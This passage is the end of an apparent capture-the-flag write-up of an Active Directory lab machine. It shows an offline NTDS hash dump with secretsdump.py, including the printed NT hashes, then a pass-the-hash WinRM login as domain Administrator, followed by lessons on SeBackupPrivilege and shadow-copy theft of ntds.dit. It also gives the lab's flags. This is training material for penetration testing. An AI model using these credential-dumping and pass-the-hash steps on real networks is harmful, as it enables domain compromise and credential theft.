With the database and its boot key in hand, `secretsdump.py -ntds NTDS -system SYSTEM LOCAL` decrypted the PEK and dumped domain hashes offline, giving me the domain `Administrator` NT hash `184fb5e5178480be64824d4cd53b99ee`.

```bash
secretsdump.py -ntds NTDS -system SYSTEM LOCAL
```

```
Impacket v0.13.1 - Copyright Fortra, LLC and its affiliated companies 

[*] Target system bootKey: 0x73d83e56de8961ca9f243e1a49638393
[*] Dumping Domain Credentials (domain\uid:rid:lmhash:nthash)
[*] PEK # 0 found and decrypted: 35840a3fd511b93cc50e3b4e255ff8c
[*] Reading and decrypting hashes from NTDS
Administrator:500:aad3b435b51404eeaad3b435b51404ee:184fb5e5178480be64824d4cd53b99ee:::
Guest:501:aad3b435b51404eeaad3b435b51404ee:31d6cfe0d16ae931b73c59d7e0c089c0:::
DC01$:1000:aad3b435b51404eeaad3b435b51404ee:7f82cc4b7ee6ca0b417c0719479dbec:::
krbtgt:502:aad3b435b51404eeaad3b435b51404ee:3c62561b6aae4adcf0d24ec87fad654a:::
audit2020:1103:aad3b435b51404eeaad3b435b51404ee:600a4062c1f2c06f9ebb22ad654aae:::
support:1104:aad3b435b51404eeaad3b435b51404ee:a658dd0c98e7ac3f46cca81ed6762d1c:::
```

![Offline NTDS Secrets Dump Recovering Domain Administrator Hash](./images/dcsync_success.png)

## Root

I authenticated over WinRM as domain `Administrator` with `184fb5e5178480be64824d4cd53b99ee` and read `root.txt` from the Administrator's desktop.

```bash
evil-winrm-py -i $ip -u Administrator -H 184fb5e5178480be64824d4cd53b99ee
```

```
[*] Connecting to '10.129.229.17:5985' as 'Administrator'
evil-winrm-py PS C:\Users\Administrator\Documents> type ../Desktop\root.txt
4375a629c7c67c8e29db269060c955cb
```

![Root Flag Captured as Administrator over WinRM](./images/root.png)

The root flag was `4375a629c7c67c8e29db269060c955cb`, and the user flag was `3920bb317a0bef51027e2852be64b543`.

---

## Lessons Learned

**Old forensic artifacts are credential stores.** A previous incident response left `lsass.zip` on a share that an auditor account could read, and one minidump contained the cached logon of `svc_backup`. Always check leftover IR/forensic shares before burning time on AD exploitation primitives, and remember that a single domain-wide password change after a breach does not invalidate credentials already captured from memory.

**`ForceChangePassword` is a full account takeover when the target has useful rights.** `support` could not get a WinRM shell, but its outbound edge to `audit2020` gave me a fresh password for an account that could read `forensic`. BloodHound's value here was turning a dead-end foothold into the exact next hop.

**Kerberos clock skew can force an NTLM-only path.** With nearly seven hours of skew and no usable NTP server, ticket-based attacks like Kerberoasting failed with `KRB_AP_ERR_SKEW` even with valid credentials. Falling back to LDAP/SMB/NTLM-based enumeration kept the engagement moving.

**Local `Administrator` and domain `Administrator` are different accounts with different hashes.** The SAM hash `67ef902eae0d740df6257f273de75051` was useless against domain WinRM and Kerberos pre-auth, which is why the local hash dead end had to be resolved by extracting NTDS instead of repeatedly retrying logons.

**`SeBackupPrivilege` plus Diskshadow is a reliable way around locked NTDS files.** DRSUAPI DCSync failed on permissions and the remote VSS path hit `rpc_s_access_denied`, but an interactive WinRM session with backup rights could create a VSS snapshot, expose it as `H:\`, and use `FILE_FLAG_BACKUP_SEMANTICS` through `Copy-FileSeBackupPrivilege` to copy `ntds.dit` and `SYSTEM` off the shadow copy for offline decryption.

**Access-denied on a single file is a clue, not a wall.** `robocopy /b` bypassed the Desktop ACL for `notes.txt` but not `root.txt`, and the note's "backup & restore things later" pointed straight at the NTDS route that actually yielded the domain admin hash.

---

## Tools & References

| Tool | Purpose |
|---|---|
| **nmap** | Port scanning, service/version detection, and clock-skew identification |
| **netexec (nxc)** | SMB/LDAP/WinRM authentication checks, share enumeration, GPP and privilege extraction, admin-count and delegation checks, and SMB spidering |
| **smbclient** | Interactive SMB browsing and file downloads from `profiles$` and `forensic` |
| **awk / dos2unix / unzip** | Parsing profile names into a user list, converting UTF-16LE captures, and unpacking `lsass.zip` |
| **Impacket (GetNPUsers.py / GetUserSPNs.py / getTGT.py / secretsdump.py)** | AS-REP roasting, Kerberoasting, TGT requests, and offline SAM/NTDS hash extraction |
| **hashcat** | Cracking the AS-REP hash with mode 18200 and rockyou |
| **bloodyad** | BloodHound collection, `ForceChangePassword` abuse, and writable AD attribute reconnaissance |
| **BloodHound CE** | Visualizing AD group memberships and the `support` → `audit2020` privilege edge |
| **pypykatz** | Parsing the LSA minidump for cached NT and Kerberos credentials |
| **evil-winrm-py** | Interactive WinRM shell, file transfer, flag retrieval, and registry hive backup |
| **Windows native utilities (reg.exe, robocopy, diskshadow, PowerShell)** | Saving registry hives, backup-semantics file copying, and creating/exposing VSS shadow copies |
| **SeBackupPrivilege DLLs** | PowerShell cmdlets using `FILE_FLAG_BACKUP_SEMANTICS` to copy files protected by ACLs |

**References:**
- [Nmap](https://nmap.org/)
- [NetExec Wiki SMB Protocol Enumeration](https://www.netexec.wiki/smb-protocol/enumeration)
- [NetExec Wiki LDAP Protocol Enumerate Group Members](https://www.netexec.wiki/ldap-protocol/enumerate-group-members)
- [BloodHound Documentation](https://bloodhound.specterops.io/)
- [bloodyAD GitHub Repository](https://github.com/CravateRouge/bloodyAD)
- [Hashcat Example Hashes (Kerberos 5 etype 23 AS-REP)](https://hashcat.net/wiki/doku.php?id=example_hashes)
- [Impacket GitHub Repository](https://github.com/fortra/impacket)
- [pypykatz GitHub Repository](https://github.com/skelsec/pypykatz)
- [evil-winrm-py GitHub Repository](https://github.com/adityatelange/evil-winrm-py)
- [Microsoft Learn diskshadow](https://learn.microsoft.com/en-us/windows-server/administration/windows-commands/diskshadow)
- [SeBackupPrivilege GitHub Repository](https://github.com/giuliano108/SeBackupPrivilege)
- [The Hacker Recipes Dumping NTDS](https://www.thehacker.recipes/ad/movement/credentials/dumping/ntds)
